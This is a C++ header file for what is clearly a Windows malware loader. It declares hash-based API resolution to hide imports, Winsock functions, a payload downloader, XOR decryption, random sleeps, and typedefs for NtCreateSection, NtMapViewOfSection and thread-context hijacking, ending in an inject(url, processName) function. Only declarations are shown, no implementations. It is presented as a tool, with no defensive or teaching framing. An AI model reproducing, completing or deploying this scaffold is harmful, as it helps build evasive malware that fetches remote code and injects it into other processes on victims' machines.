#pragma once


#include <windows.h>      // Core Windows API (CreateProcess, VirtualAlloc, etc.)
#include <tlhelp32.h>     // ToolHelp API: process and thread snapshots (e.g., CreateToolhelp32Snapshot)
#include <winternl.h>     // Internal Windows NT API structures and functions (NTSTATUS, PEB, etc.)
#include <vector>         

#include <iostream>       // Input/output stream (std::cout, std::cin)
#include <thread>         // Multithreading (std::thread)
#include <random>         // Random number generation (std::random_device, std::mt19937, std::uniform_int_distribution)
#include <regex>
#include <tuple>
using namespace std;


extern DWORD hkernel;
extern DWORD hNtdllDLL;
extern DWORD hWs2_32;
extern DWORD hCreateToolhelp32Snapshot;
extern DWORD hProcess32FirstW;
extern DWORD hProcess32NextW;
extern DWORD hCloseHandle;
extern DWORD hThread32First;
extern DWORD hThread32Next;
extern DWORD hNtCreateSection;
extern DWORD hNtMapViewOfSection;
extern DWORD hNtUnmapViewOfSection;
extern DWORD hOpenThread;
extern DWORD hResumeThread;
extern DWORD hSuspendThread;
extern DWORD hGetThreadContext;
extern DWORD hSetThreadContext;
extern DWORD hOpenProcess;

extern DWORD hWSAStartup;
extern DWORD hSocket;
extern DWORD hInetPton;
extern DWORD hConnect;
extern DWORD hSend;
extern DWORD hRecv;
extern DWORD hClosesocket;
extern DWORD hWSACleanup;
extern DWORD hHtons;


extern const  int sleepTime;

extern HMODULE ntdll;
extern HMODULE kernel32;

// WSAStartup: Initialize Winsock
typedef int (WINAPI* pWSAStartup)(
    WORD wVersionRequested,
    LPWSADATA lpWSAData
);
typedef SOCKET (WINAPI* pSocket)(
    int af,
    int type,
    int protocol
);
// InetPton: Convert IP string to binary format
typedef int (WINAPI* pInetPton)(
    INT Family,
    PCWSTR pszAddrString,
    PVOID pAddrBuf
);

// Connect: Connect to a remote socket
typedef int (WINAPI* pConnect)(
    SOCKET s,
    const struct sockaddr* name,
    int namelen
);

// Send: Send data on a connected socket
typedef int (WINAPI* pSend)(
    SOCKET s,
    const char* buf,
    int len,
    int flags
);

// Recv: Receive data from a socket
typedef int (WINAPI* pRecv)(
    SOCKET s,
    char* buf,
    int len,
    int flags
);

// Closesocket: Close a socket
typedef int (WINAPI* pClosesocket)(
    SOCKET s
);

// WSACleanup: Terminate Winsock
typedef int (WINAPI* pWSACleanup)(
    void
);

// Htons: Convert host to network short (16-bit)
typedef u_short (WINAPI* pHtons)(
    u_short hostshort
);



// OpenProcess: opens a handle to a process
// dwDesiredAccess: requested access rights (PROCESS_ALL_ACCESS, PROCESS_VM_READ, etc.)
// bInheritHandle: whether child processes inherit the handle
// dwProcessId: ID of the target process
typedef HANDLE(WINAPI* PFN_OpenProcess)(
    DWORD dwDesiredAccess,
    BOOL  bInheritHandle,
    DWORD dwProcessId
);

// SECTION_INHERIT: used in NtMapViewOfSection to define sharing behavior
typedef enum _SECTION_INHERIT {
    ViewShare = 1, // Section is shared across processes
    ViewUnmap = 2  // Section is unmapped when the mapping handle is closed
} SECTION_INHERIT;

// CreateToolhelp32Snapshot: takes a snapshot of processes, threads, modules, etc.
// dwFlags: what to include in the snapshot (TH32CS_SNAPPROCESS, TH32CS_SNAPTHREAD, etc.)
// th32ProcessID: target process ID for module/thread snapshots (0 = all)
typedef HANDLE(WINAPI* pCreateToolhelp32Snapshot)(
    DWORD dwFlags,
    DWORD th32ProcessID
);

// Process32First: retrieves information about the first process in a snapshot
// hSnapshot: handle from CreateToolhelp32Snapshot
// lppe: pointer to PROCESSENTRY32 structure to receive info
typedef BOOL(WINAPI* pProcess32First)(
    HANDLE hSnapshot,
    PROCESSENTRY32W* lppe
);

// Process32Next: retrieves info about the next process in a snapshot
typedef BOOL(WINAPI* pProcess32Next)(
    HANDLE hSnapshot,
    PROCESSENTRY32W* lppe
);

// Thread32First: retrieves information about the first thread in a snapshot
typedef BOOL(WINAPI* pThread32First)(
    HANDLE hSnapshot,
    LPTHREADENTRY32 lpte
);

// Thread32Next: retrieves info about the next thread in a snapshot
typedef BOOL(WINAPI* pThread32Next)(
    HANDLE hSnapshot,
    LPTHREADENTRY32 lpte
);

// OpenThread: opens a handle to a thread
// dwDesiredAccess: requested access rights for the thread
// bInheritHandle: whether the handle is inheritable
// dwThreadId: target thread ID
typedef HANDLE(WINAPI* pOpenThread)(
    DWORD dwDesiredAccess,
    BOOL bInheritHandle,
    DWORD dwThreadId
);

// SetThreadContext: sets the CPU context of a thread (used in injection/hijacking)
// hThread: handle to target thread
// lpContext: pointer to CONTEXT structure with registers info
typedef BOOL(WINAPI* pSetThreadContext)(
    HANDLE hThread,
    const CONTEXT* lpContext
);

// GetThreadContext: retrieves the CPU context of a thread
typedef BOOL(WINAPI* pGetThreadContext)(
    HANDLE hThread,
    LPCONTEXT lpContext
);

// SuspendThread: suspends a thread
typedef DWORD(WINAPI* pSuspendThread)(
    HANDLE hThread
);

// ResumeThread: resumes a suspended thread
typedef DWORD(WINAPI* pResumeThread)(
    HANDLE hThread
);

// CloseHandle: closes an open object handle (process, thread, file, etc.)
typedef BOOL(WINAPI* pCloseHandle)(
    HANDLE hObject
);

// NtProtectVirtualMemory: changes protection of a region in virtual memory
// ProcessHandle: target process
// BaseAddress: pointer to base address of memory region
// NumberOfBytesToProtect: size of memory region
// NewAccessProtection: new protection flags (PAGE_EXECUTE_READWRITE, etc.)
// OldAccessProtection: receives previous protection flags
typedef NTSTATUS(NTAPI* pNtProtectVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    PSIZE_T NumberOfBytesToProtect,
    ULONG NewAccessProtection,
    PULONG OldAccessProtection
);

// NtCreateSection: creates a section object (used for shared memory or injection)
// SectionHandle: receives handle to section
// DesiredAccess: access rights (SECTION_ALL_ACCESS, etc.)
// ObjectAttributes: usually nullptr for default
// MaximumSize: size of section
// SectionPageProtection: memory protection (PAGE_READWRITE, etc.)
// AllocationAttributes: SEC_COMMIT, SEC_IMAGE, etc.
// FileHandle: optional file handle to back section
typedef NTSTATUS(NTAPI* pNtCreateSection)(
    PHANDLE SectionHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PLARGE_INTEGER MaximumSize,
    ULONG SectionPageProtection,
    ULONG AllocationAttributes,
    HANDLE FileHandle
);

// NtMapViewOfSection: maps a section into process memory
// SectionHandle: handle from NtCreateSection
// ProcessHandle: target process
// BaseAddress: receives address of mapped section
// ZeroBits: number of high-order zero bits (usually 0)
// CommitSize: optional commit size (0 = full)
// SectionOffset: offset in section (can be nullptr)
// ViewSize: size of view (adjusted on return)
// InheritDisposition: ViewShare or ViewUnmap
// AllocationType: MEM_RESERVE, MEM_COMMIT, etc.
// Win32Protect: PAGE_EXECUTE_READ, PAGE_READWRITE, etc.
typedef NTSTATUS(NTAPI* pNtMapViewOfSection)(
    HANDLE SectionHandle,
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits,
    SIZE_T CommitSize,
    PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize,
    SECTION_INHERIT InheritDisposition,
    ULONG AllocationType,
    ULONG Win32Protect
);

// NtUnmapViewOfSection: unmaps a section from process memory
typedef NTSTATUS(NTAPI* pNtUnmapViewOfSection)(
    HANDLE ProcessHandle,
    PVOID BaseAddress
);




// Core functions
DWORD CalculateHash(const char* functionName);
HMODULE ManualGetModuleHandle(DWORD modulehash);
FARPROC ManualGetProcAddress(HMODULE hModule, DWORD functionhash);
bool findProcess(string& pName, DWORD& processID, DWORD& threadId);
void randomSleep();

// Payload functions
tuple<bool, int, string, string> extractUrlComponents(string url);
bool downloadPayload(char* outBuffer, long& len, char* url);
void XorDecrypt(char* data, size_t len, const char* key, size_t keyLen);

// Injection function
int inject(char* url, char* processName);